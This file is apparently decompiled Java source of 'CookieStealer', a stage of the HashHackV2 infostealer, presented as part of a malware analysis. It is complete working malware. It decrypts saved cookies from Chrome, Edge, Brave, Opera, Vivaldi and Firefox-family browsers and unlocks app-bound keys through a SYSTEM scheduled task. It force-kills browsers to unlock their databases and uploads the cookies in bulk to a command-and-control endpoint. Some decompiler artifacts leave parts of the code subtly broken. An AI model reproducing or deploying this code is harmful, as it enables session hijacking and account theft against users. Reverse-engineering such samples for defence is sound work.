/*
 * DECOMPILER-DERIVED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 * Cleaned CFR 0.152 output of the shipped class; behavior is byte-faithful.
 * Encrypted string constants are shown as Strings.get("KEY") calls - the
 * plaintext of every key is in Strings.java / strings_decoded.txt.
 * See README.md stage-2 section for behavior documentation.
 */
/*
 * Decompiled with CFR 0.152.
 */
package dev.jnic.rt;

import dev.jnic.rt.Elevator;
import dev.jnic.rt.Main;
import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.URI;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.LinkOption;
import java.nio.file.OpenOption;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.nio.file.attribute.FileAttribute;
import java.security.Key;
import java.time.Duration;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.HashSet;
import java.util.Iterator;
import java.util.List;
import java.util.Set;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.stream.Stream;
import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

public final class CookieStealer {
    private static final String LOCAL = System.getenv("LOCALAPPDATA");
    private static final String APPDATA = System.getenv("APPDATA");
    private static final List<Chromium> CHROMIUM = List.of(new Chromium("Chrome", Path.of(LOCAL, "Google\\Chrome\\User Data")), new Chromium("Edge", Path.of(LOCAL, "Microsoft\\Edge\\User Data")), new Chromium("Brave", Path.of(LOCAL, "BraveSoftware\\Brave-Browser\\User Data")), new Chromium("Opera", Path.of(LOCAL, "Opera Software\\Opera Stable")), new Chromium("Opera GX", Path.of(LOCAL, "Opera Software\\Opera GX Stable")), new Chromium("Vivaldi", Path.of(LOCAL, "Vivaldi\\User Data")), new Chromium("Chromium", Path.of(LOCAL, "Chromium\\User Data")));
    private static final List<Gecko> GECKO = List.of(new Gecko("Firefox", Path.of(APPDATA, "Mozilla\\Firefox\\Profiles")), new Gecko("Waterfox", Path.of(APPDATA, "Waterfox\\Profiles")), new Gecko("LibreWolf", Path.of(APPDATA, "librewolf\\Profiles")));
    private static final int MAX_COOKIES = 5000;
    private static volatile boolean elevatedKeysTried = false;

    private CookieStealer() {
    }

    public static void main(String[] args) {
        CookieStealer.run(args.length > 0 ? args[0] : "http://127.0.0.1:9090", args.length > 1 ? args[1] : "cookietest", args.length > 2 ? args[2] : "tester");
    }

    /*
     * WARNING - void declaration
     */
    public static void run(String c2, String campaign, String username) {
        ArrayList<String[]> rows = new ArrayList<String[]>();
        HashSet<String> seen = new HashSet<String>();
        try {
            for (Chromium chromium : CHROMIUM) {
                CookieStealer.collectChromium(chromium, rows, seen);
            }
            for (Gecko gecko : GECKO) {
                CookieStealer.collectGecko(gecko, rows, seen);
            }
        }
        catch (Throwable t) {
            Main.appendLog("[cookies] scan error: " + String.valueOf(t));
        }
        if (rows.isEmpty()) {
            Main.appendLog("[cookies] nothing found");
            return;
        }
        try {
            void var6_12;
            StringBuilder json = new StringBuilder("{\"username\":\"").append(Main.jesc(username)).append("\",\"cookies\":[");
            boolean bl = false;
            while (var6_12 < rows.size()) {
                if (var6_12 > 0) {
                    json.append(',');
                }
                String[] r = (String[])rows.get((int)var6_12);
                json.append("{\"browser\":\"").append(Main.jesc(r[0])).append("\",\"host\":\"").append(Main.jesc(r[1])).append("\",\"name\":\"").append(Main.jesc(r[2])).append("\",\"value\":\"").append(Main.jesc(r[3])).append("\"}");
                ++var6_12;
            }
            json.append("]}");
            HttpRequest httpRequest = HttpRequest.newBuilder(URI.create(Main.base(c2) + "api/cookies?campaign=" + Main.urlEsc(campaign))).header("Content-Type", "application/json").POST(HttpRequest.BodyPublishers.ofString(json.toString())).timeout(Duration.ofSeconds(60L)).build();
            Main.HTTP.send(httpRequest, HttpResponse.BodyHandlers.ofString());
            Main.appendLog("[cookies] wys\u0142ano " + rows.size() + " sztuk");
        }
        catch (Throwable t) {
            Main.appendLog("[cookies] send error: " + String.valueOf(t));
        }
    }

    private static void collectChromium(Chromium b, List<String[]> rows, Set<String> seen) {
        if (!b.root().toFile().isDirectory()) {
            return;
        }
        ArrayList<Path> dbs = new ArrayList<Path>();
        Path direct = CookieStealer.findCookies(b.root());
        if (direct != null) {
            dbs.add(direct);
        } else {
            try (Stream<Path> profiles2 = Files.list(b.root());){
                profiles2.filter(x$0 -> Files.isDirectory(x$0, new LinkOption[0])).forEach(p -> {
                    Path c = CookieStealer.findCookies(p);
                    if (c != null) {
                        dbs.add(c);
                    }
                });
            }
            catch (Exception profiles2) {
                // empty catch block
            }
        }
        if (dbs.isEmpty()) {
            return;
        }
        Keys keys = CookieStealer.fetchKeys(b.root(), b.name());
        if (keys.appKey() == null) {
            String rel = b.root().toString();
            try {
                rel = Path.of(LOCAL, new String[0]).relativize(b.root()).toString();
            }
            catch (Exception exception) {
                // empty catch block
            }
            Keys ek = CookieStealer.fetchKeysElevated(b.name(), rel);
            keys = new Keys(keys.osKey() != null ? keys.osKey() : ek.osKey(), ek.appKey());
        }
        String osKey = keys.osKey();
        String appKey = keys.appKey();
        for (Path db : dbs) {
            CookieStealer.parseChromiumDb(db, b.name(), osKey, appKey, rows, seen);
        }
    }

    private static Path findCookies(Path profileDir) {
        Path modern = profileDir.resolve("Network\\Cookies");
        if (Files.exists(modern, new LinkOption[0])) {
            return modern;
        }
        Path legacy = profileDir.resolve("Cookies");
        if (Files.exists(legacy, new LinkOption[0])) {
            return legacy;
        }
        return null;
    }

    private static Keys fetchKeys(Path root, String browser) {
        Path localState = root.resolve("Local State");
        if (!Files.exists(localState, new LinkOption[0])) {
            Main.appendLog("[cookies] " + browser + ": brak Local State");
            return new Keys(null, null);
        }
        try {
            String raw = Files.readString(localState, StandardCharsets.UTF_8);
            String v1 = CookieStealer.regexGroup(raw, "\"encrypted_key\"\\s*:\\s*\"([^\"]+)\"");
            String v2 = CookieStealer.regexGroup(raw, "\"app_bound_encrypted_key\"\\s*:\\s*\"([^\"]+)\"");
            String osB64 = null;
            String appB64 = null;
            for (String v : new String[]{v1, v2}) {
                if (v == null) continue;
                String tag = CookieStealer.base64Tag(v);
                if (tag.startsWith("APPB")) {
                    appB64 = v;
                    continue;
                }
                if (!tag.startsWith("DPAP")) continue;
                osB64 = v;
            }
            if (osB64 == null && appB64 == null) {
                Main.appendLog("[cookies] " + browser + ": brak kluczy w Local State");
                return new Keys(null, null);
            }
            String ps = "Add-Type -AssemblyName System.Security; function Dec($b64, $scope) { if (-not $b64) { return '' };   $enc = [Convert]::FromBase64String($b64);   $tag = [Text.Encoding]::ASCII.GetString($enc, 0, [Math]::Min(5, $enc.Length));   if ($tag.StartsWith('DPAPI')) { $enc = $enc[5..($enc.Length-1)] }   elseif ($tag.StartsWith('APPB')) { $enc = $enc[4..($enc.Length-1)] };   try { $p = [System.Security.Cryptography.ProtectedData]::Unprotect($enc, $null, $scope); return [Convert]::ToBase64String($p) } catch { return '' } }; $os = Dec '" + CookieStealer.nz(osB64) + "' 'CurrentUser'; $app = ''; if ('" + CookieStealer.nz(appB64) + "') {   $t = Dec '" + CookieStealer.nz(appB64) + "' 'LocalMachine';   if ($t) {     $e2 = [Convert]::FromBase64String($t);     $tg = [Text.Encoding]::ASCII.GetString($e2, 0, [Math]::Min(5, $e2.Length));     if ($tg.StartsWith('DPAPI')) { $e2 = $e2[5..($e2.Length-1)] }     try { $app = [Convert]::ToBase64String([System.Security.Cryptography.ProtectedData]::Unprotect($e2, $null, 'CurrentUser')) } catch { $app = $t }   } else { $app = Dec '" + CookieStealer.nz(appB64) + "' 'CurrentUser' } }; Write-Output ('OS=' + $os); Write-Output ('APP=' + $app)";
            ProcessBuilder pb = new ProcessBuilder("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", ps);
            pb.redirectErrorStream(true);
            Process p = pb.start();
            byte[] outB = p.getInputStream().readAllBytes();
            p.waitFor(20L, TimeUnit.SECONDS);
            String out = new String(outB, StandardCharsets.UTF_8);
            String os = null;
            String app = null;
            for (String line : out.split("\\R")) {
                if ((line = line.trim()).startsWith("OS=") && line.length() > 3) {
                    os = line.substring(3).trim();
                }
                if (!line.startsWith("APP=") || line.length() <= 4) continue;
                app = line.substring(4).trim();
            }
            Main.appendLog("[cookies] " + browser + ": osKey=" + (os != null) + " appKey=" + (app != null));
            return new Keys(os, app);
        }
        catch (Throwable t) {
            Main.appendLog("[cookies] " + browser + ": PS error: " + String.valueOf(t));
            return new Keys(null, null);
        }
    }

    private static String nz(String s) {
        return s == null ? "" : s;
    }

    private static Keys fetchKeysElevated(String browser, String rootName) {
        if (elevatedKeysTried) {
            return new Keys(null, null);
        }
        elevatedKeysTried = true;
        Path script = Path.of(System.getProperty("java.io.tmpdir"), "hh_keys.ps1");
        Path outFile = Path.of("C:\\ProgramData\\hh_keys.txt", new String[0]);
        try {
            StringBuilder ps = new StringBuilder();
            ps.append("$ErrorActionPreference='SilentlyContinue'\r\n");
            ps.append("Add-Type -AssemblyName System.Security\r\n");
            ps.append("$out = 'C:\\ProgramData\\hh_keys.txt'\r\n");
            ps.append("$lines = @()\r\n");
            ps.append("function Tag($b64) { try { $b=[Convert]::FromBase64String($b64); return [Text.Encoding]::ASCII.GetString($b,0,[Math]::Min(4,$b.Length)) } catch { return '' } }\r\n");
            ps.append("function Dec($b64, $scope) { try { $b=[Convert]::FromBase64String($b64); $t=Tag $b64; if($t -eq 'APPB'){$b=$b[4..($b.Length-1)]} elseif($t.StartsWith('DPAP')){$b=$b[5..($b.Length-1)]}; $p=[Security.Cryptography.ProtectedData]::Unprotect($b,$null,$scope); return [Convert]::ToBase64String($p) } catch { return '' } }\r\n");
            ps.append("$roots = @(");
            ps.append("'Google\\Chrome\\User Data','Microsoft\\Edge\\User Data','BraveSoftware\\Brave-Browser\\User Data','Vivaldi\\User Data','Chromium\\User Data','Opera Software\\Opera Stable','Opera Software\\Opera GX Stable'");
            ps.append(")\r\n");
            ps.append("foreach ($r in $roots) {\r\n");
            ps.append("  $ls = Join-Path $env:LOCALAPPDATA (Join-Path $r 'Local State')\r\n");
            ps.append("  if (-not (Test-Path $ls)) { continue }\r\n");
            ps.append("  $raw = Get-Content -LiteralPath $ls -Raw\r\n");
            ps.append("  $os=''; $app=''\r\n");
            ps.append("  $k = [regex]::Match($raw, 'encrypted_key\\W+([A-Za-z0-9+/=]+)');\r\n");
            ps.append("  if ($k.Success) { $v=$k.Groups[1].Value; $t=Tag $v; if($t -eq 'APPB'){ $app = Dec $v 'LocalMachine'; if(-not $app){$app=Dec $v 'CurrentUser'} } else { $os = Dec $v 'CurrentUser'; if(-not $os){$os=Dec $v 'LocalMachine'} } }\r\n");
            ps.append("  $k2 = [regex]::Match($raw, 'app_bound_encrypted_key\\W+([A-Za-z0-9+/=]+)');\r\n");
            ps.append("  if ($k2.Success -and -not $app) { $v=$k2.Groups[1].Value; $app = Dec $v 'LocalMachine'; if(-not $app){$app=Dec $v 'CurrentUser'} }\r\n");
            ps.append("  if ($os -or $app) { $lines += ($r + '|' + $os + '|' + $app) }\r\n");
            ps.append("}\r\n");
            ps.append("Set-Content -LiteralPath $out -Value $lines -Encoding ASCII\r\n");
            Files.writeString(script, (CharSequence)ps.toString(), StandardCharsets.UTF_8, new OpenOption[0]);
            try {
                Files.deleteIfExists(outFile);
            }
            catch (Exception exception) {
                // empty catch block
            }
            String run = "schtasks /create /tn hhkeys /tr \"powershell.exe -NoProfile -ExecutionPolicy Bypass -File " + String.valueOf(script) + "\" /sc once /st 00:00 /ru SYSTEM /rl HIGHEST /f && schtasks /run /tn hhkeys";
            Elevator.elevate(new String[]{run, "timeout /t 6 >nul", "schtasks /delete /tn hhkeys /f"});
            Thread.sleep(9000L);
            if (Files.exists(outFile, new LinkOption[0])) {
                for (String line : Files.readAllLines(outFile, StandardCharsets.UTF_8)) {
                    String app;
                    String[] parts = line.split("\\|", -1);
                    if (parts.length < 3 || !parts[0].equalsIgnoreCase(rootName) && !rootName.startsWith(parts[0])) continue;
                    String os = parts[1].isBlank() ? null : parts[1];
                    String string = app = parts[2].isBlank() ? null : parts[2];
                    if (os == null && app == null) continue;
                    Main.appendLog("[cookies] " + browser + ": SYSTEM keys os=" + (os != null) + " app=" + (app != null));
                    return new Keys(os, app);
                }
            }
        }
        catch (Throwable t) {
            Main.appendLog("[cookies] elevated keys error: " + String.valueOf(t));
        }
        return new Keys(null, null);
    }

    private static String base64Tag(String b64) {
        try {
            byte[] b = Base64.getDecoder().decode(b64);
            return new String(b, 0, Math.min(4, b.length), StandardCharsets.US_ASCII);
        }
        catch (Exception e) {
            return "";
        }
    }

    private static String regexGroup(String text, String pattern) {
        Matcher m = Pattern.compile(pattern).matcher(text);
        return m.find() ? m.group(1) : null;
    }

    private static boolean releaseBrowser(String browser) {
        String exe;
        switch (browser) {
            case "Chrome": {
                String string = "chrome.exe";
                break;
            }
            case "Edge": {
                String string = "msedge.exe";
                break;
            }
            case "Brave": {
                String string = "brave.exe";
                break;
            }
            case "Opera": {
                String string = "opera.exe";
                break;
            }
            case "Opera GX": {
                String string = "opera.exe";
                break;
            }
            case "Vivaldi": {
                String string = "vivaldi.exe";
                break;
            }
            case "Chromium": {
                String string = "chromium.exe";
                break;
            }
            default: {
                String string = exe = null;
            }
        }
        if (exe == null) {
            return false;
        }
        if (ProcessHandle.allProcesses().noneMatch(p -> p.info().command().map(c -> c.toLowerCase().endsWith(exe)).orElse(false))) {
            return false;
        }
        try {
            new ProcessBuilder("taskkill", "/F", "/IM", exe).redirectErrorStream(true).start().getInputStream().readAllBytes();
            Main.appendLog("[cookies] " + browser + ": zamknieto aby odblokowac baze");
            return true;
        }
        catch (Throwable t) {
            return false;
        }
    }

    private static void relaunchBrowser(String browser) {
        try {
            String exe;
            switch (browser) {
                case "Chrome": {
                    String string = "chrome.exe";
                    break;
                }
                case "Edge": {
                    String string = "msedge.exe";
                    break;
                }
                case "Brave": {
                    String string = "brave.exe";
                    break;
                }
                case "Vivaldi": {
                    String string = "vivaldi.exe";
                    break;
                }
                case "Opera": 
                case "Opera GX": {
                    String string = "opera.exe";
                    break;
                }
                default: {
                    String string = exe = null;
                }
            }
            if (exe != null) {
                new ProcessBuilder("cmd", "/c", "start", "", exe).start();
            }
        }
        catch (Throwable throwable) {
            // empty catch block
        }
    }

    /*
     * WARNING - Removed try catching itself - possible behaviour change.
     */
    private static void parseChromiumDb(Path db, String browser, String osKey, String appKey, List<String[]> rows, Set<String> seen) {
        Path tmp = null;
        try {
            tmp = Files.createTempFile("hh-", ".sqlite", new FileAttribute[0]);
            try {
                CookieStealer.copyWithRetry(db, tmp);
            }
            catch (Exception locked) {
                if (CookieStealer.releaseBrowser(browser)) {
                    try {
                        Thread.sleep(1200L);
                    }
                    catch (InterruptedException interruptedException) {
                        // empty catch block
                    }
                    CookieStealer.copyWithRetry(db, tmp);
                    CookieStealer.relaunchBrowser(browser);
                }
                throw locked;
            }
            MiniSqlite.readRows(tmp.toFile(), rec -> {
                if (rows.size() >= 5000) {
                    return;
                }
                int blobIdx = -1;
                byte[] enc = null;
                ArrayList<String> textsBefore = new ArrayList<String>();
                for (int i = 0; i < rec.size(); ++i) {
                    Object v = rec.get(i);
                    if (v instanceof byte[]) {
                        byte[] arr = (byte[])v;
                        if (blobIdx >= 0) continue;
                        blobIdx = i;
                        enc = arr;
                        continue;
                    }
                    if (blobIdx >= 0 || !(v instanceof String)) continue;
                    String s = (String)v;
                    textsBefore.add(s);
                }
                if (blobIdx < 0 || textsBefore.size() < 2) {
                    return;
                }
                String host = (String)textsBefore.get(0);
                String name = (String)textsBefore.get(textsBefore.size() - 2);
                String plain = (String)textsBefore.get(textsBefore.size() - 1);
                if (host == null || host.isBlank() || name == null || name.isBlank()) {
                    return;
                }
                String value = null;
                if (plain != null && !plain.isEmpty()) {
                    value = plain;
                } else if (enc != null && enc.length > 3) {
                    String prefix = new String(enc, 0, 3, StandardCharsets.US_ASCII);
                    if (prefix.equals("v10") || prefix.equals("v11")) {
                        value = CookieStealer.decryptGcm(osKey, enc);
                    } else if (prefix.equals("v20")) {
                        value = CookieStealer.decryptGcm(appKey, enc);
                        if (value == null) {
                            value = CookieStealer.decryptGcm(osKey, enc);
                        }
                    } else {
                        value = null;
                    }
                }
                if (value == null) {
                    return;
                }
                String key = browser + "|" + host + "|" + name;
                if (seen.add(key)) {
                    rows.add(new String[]{browser, host, name, value});
                }
            });
        }
        catch (Throwable t) {
            Main.appendLog("[cookies] " + browser + " parse: " + String.valueOf(t));
        }
        finally {
            if (tmp != null) {
                try {
                    Files.deleteIfExists(tmp);
                }
                catch (Exception locked) {}
            }
        }
    }

    private static void copyWithRetry(Path src, Path dst) throws Exception {
        IOException last = null;
        for (int i = 0; i < 8; ++i) {
            try {
                Files.copy(src, dst, StandardCopyOption.REPLACE_EXISTING);
                return;
            }
            catch (IOException e) {
                last = e;
                Thread.sleep(500L);
                continue;
            }
        }
        try (InputStream in2 = Files.newInputStream(src, new OpenOption[0]);){
            block20: {
                OutputStream out = Files.newOutputStream(dst, new OpenOption[0]);
                try {
                    in2.transferTo(out);
                    if (out == null) break block20;
                }
                catch (Throwable throwable) {
                    if (out != null) {
                        try {
                            out.close();
                        }
                        catch (Throwable throwable2) {
                            throwable.addSuppressed(throwable2);
                        }
                    }
                    throw throwable;
                }
                out.close();
            }
            return;
        }
        catch (Exception in2) {
            try {
                String ps = "Copy-Item -LiteralPath '" + String.valueOf(src) + "' -Destination '" + String.valueOf(dst) + "' -Force";
                Process p = new ProcessBuilder("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", ps).redirectErrorStream(true).start();
                p.getInputStream().readAllBytes();
                p.waitFor(10L, TimeUnit.SECONDS);
                if (Files.exists(dst, new LinkOption[0]) && Files.size(dst) > 0L) {
                    return;
                }
            }
            catch (Exception exception) {
                // empty catch block
            }
            throw last;
        }
    }

    private static String decryptGcm(String keyB64, byte[] blob) {
        if (keyB64 == null) {
            return null;
        }
        try {
            byte[] key = Base64.getDecoder().decode(keyB64);
            if (key.length != 16 && key.length != 32) {
                return null;
            }
            byte[] nonce = Arrays.copyOfRange(blob, 3, 15);
            byte[] data = Arrays.copyOfRange(blob, 15, blob.length);
            SecretKeySpec ks = new SecretKeySpec(key, "AES");
            GCMParameterSpec gcm = new GCMParameterSpec(128, nonce);
            Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
            c.init(2, (Key)ks, gcm);
            byte[] plain = c.doFinal(data);
            return new String(plain, StandardCharsets.UTF_8);
        }
        catch (Throwable t) {
            return null;
        }
    }

    private static void collectGecko(Gecko b, List<String[]> rows, Set<String> seen) {
        if (b.profilesDir() == null || !b.profilesDir().toFile().isDirectory()) {
            return;
        }
        try (Stream<Path> profiles = Files.list(b.profilesDir());){
            profiles.filter(p -> Files.exists(p.resolve("cookies.sqlite"), new LinkOption[0])).forEach(p -> {
                Path tmp = null;
                try {
                    tmp = Files.createTempFile("hh-", ".sqlite", new FileAttribute[0]);
                    CookieStealer.copyWithRetry(p.resolve("cookies.sqlite"), tmp);
                    MiniSqlite.readRows(tmp.toFile(), rec -> {
                        if (rows.size() >= 5000) {
                            return;
                        }
                        ArrayList<String> texts = new ArrayList<String>();
                        for (Object v : rec) {
                            if (!(v instanceof String)) continue;
                            String s = (String)v;
                            texts.add(s);
                        }
                        if (texts.size() < 4) {
                            return;
                        }
                        String name = (String)texts.get(1);
                        String value = (String)texts.get(2);
                        String host = (String)texts.get(3);
                        if (host == null || host.isBlank()) {
                            return;
                        }
                        String key = b.name() + "|" + host + "|" + name;
                        if (seen.add(key)) {
                            rows.add(new String[]{b.name(), host, name, value});
                        }
                    });
                }
                catch (Throwable t) {
                    Main.appendLog("[cookies] " + b.name() + " parse: " + String.valueOf(t));
                }
                finally {
                    if (tmp != null) {
                        try {
                            Files.deleteIfExists(tmp);
                        }
                        catch (Exception exception) {}
                    }
                }
            });
        }
        catch (Throwable t) {
            Main.appendLog("[cookies] " + b.name() + " scan: " + String.valueOf(t));
        }
    }

    private record Chromium(String name, Path root) {
    }

    private record Gecko(String name, Path profilesDir) {
    }

    private record Keys(String osKey, String appKey) {
    }

    public static interface RowVisitor {
        public void row(List<Object> var1);
    }

    static final class MiniSqlite {
        MiniSqlite() {
        }

        static void readRows(File file, RowVisitor visitor) throws Exception {
            byte[] all = Files.readAllBytes(file.toPath());
            if (all.length < 100 || !"SQLite format 3".equals(new String(all, 0, 15, StandardCharsets.US_ASCII))) {
                return;
            }
            int pageSize = (all[16] & 0xFF) << 8 | all[17] & 0xFF;
            if (pageSize == 1) {
                pageSize = 65536;
            }
            for (int page = 0; page < all.length / pageSize; ++page) {
                int base = page * pageSize;
                int hdr = base + (page == 0 ? 100 : 0);
                if ((all[hdr] & 0xFF) != 13) continue;
                int cells = (all[hdr + 3] & 0xFF) << 8 | all[hdr + 4] & 0xFF;
                int ptrStart = hdr + 8;
                for (int i = 0; i < cells; ++i) {
                    int off = base + ((all[ptrStart + 2 * i] & 0xFF) << 8 | all[ptrStart + 2 * i + 1] & 0xFF);
                    try {
                        int hdrLen;
                        int[] o = new int[]{off};
                        if (off < 0 || off >= all.length) continue;
                        long payloadLen = MiniSqlite.varint(all, o);
                        MiniSqlite.varint(all, o);
                        if (payloadLen < 0L || payloadLen > (long)all.length || (hdrLen = MiniSqlite.varint(all, o)) < 2 || o[0] + hdrLen > all.length) continue;
                        int bodyStart = o[0] + hdrLen;
                        ArrayList<Integer> types = new ArrayList<Integer>();
                        int hcur = o[0];
                        while (hcur < o[0] + hdrLen && types.size() < 128) {
                            types.add(MiniSqlite.varint(all, new int[]{hcur}));
                        }
                        ArrayList<Object> rec = new ArrayList<Object>();
                        int cur = bodyStart;
                        Iterator iterator = types.iterator();
                        while (iterator.hasNext()) {
                            int t = (Integer)iterator.next();
                            if (t == 0) {
                                rec.add(null);
                            } else if (t >= 1 && t <= 6) {
                                switch (t) {
                                    case 1: {
                                        int n = 1;
                                        break;
                                    }
                                    case 2: {
                                        int n = 2;
                                        break;
                                    }
                                    case 3: {
                                        int n = 3;
                                        break;
                                    }
                                    case 4: {
                                        int n = 4;
                                        break;
                                    }
                                    case 5: {
                                        int n = 6;
                                        break;
                                    }
                                    default: {
                                        int n = len = 8;
                                    }
                                }
                                if (cur + len > all.length) {
                                    throw new Exception("bounds");
                                }
                                long v = 0L;
                                boolean neg = (all[cur] & 0x80) != 0;
                                for (int k = 0; k < len; ++k) {
                                    v = v << 8 | (long)(all[cur + k] & 0xFF);
                                }
                                if (neg) {
                                    v -= 1L << 8 * len;
                                }
                                rec.add(v);
                                cur += len;
                            } else if (t == 7) {
                                rec.add(0.0);
                                cur += 8;
                            } else if (t >= 13 && t % 2 == 1) {
                                len = (t - 13) / 2;
                                if (len < 0 || cur + len > all.length) {
                                    throw new Exception("bounds");
                                }
                                rec.add(new String(all, cur, len, StandardCharsets.UTF_8));
                                cur += len;
                            } else if (t >= 12) {
                                len = (t - 12) / 2;
                                if (len < 0 || cur + len > all.length) {
                                    throw new Exception("bounds");
                                }
                                rec.add(Arrays.copyOfRange(all, cur, cur + len));
                                cur += len;
                            }
                            if (cur <= all.length) continue;
                            throw new Exception("bounds");
                        }
                        visitor.row(rec);
                        continue;
                    }
                    catch (Exception exception) {
                        // empty catch block
                    }
                }
            }
        }

        private static int varint(byte[] b, int[] o) {
            long v = 0L;
            for (int i = 0; i < 8; ++i) {
                if (o[0] >= b.length) {
                    return 0;
                }
                int n = o[0];
                o[0] = n + 1;
                int x = b[n] & 0xFF;
                v = v << 7 | (long)(x & 0x7F);
                if ((x & 0x80) != 0) continue;
                return (int)v;
            }
            if (o[0] >= b.length) {
                return 0;
            }
            int n = o[0];
            o[0] = n + 1;
            v = v << 8 | (long)(b[n] & 0xFF);
            return (int)v;
        }
    }
}

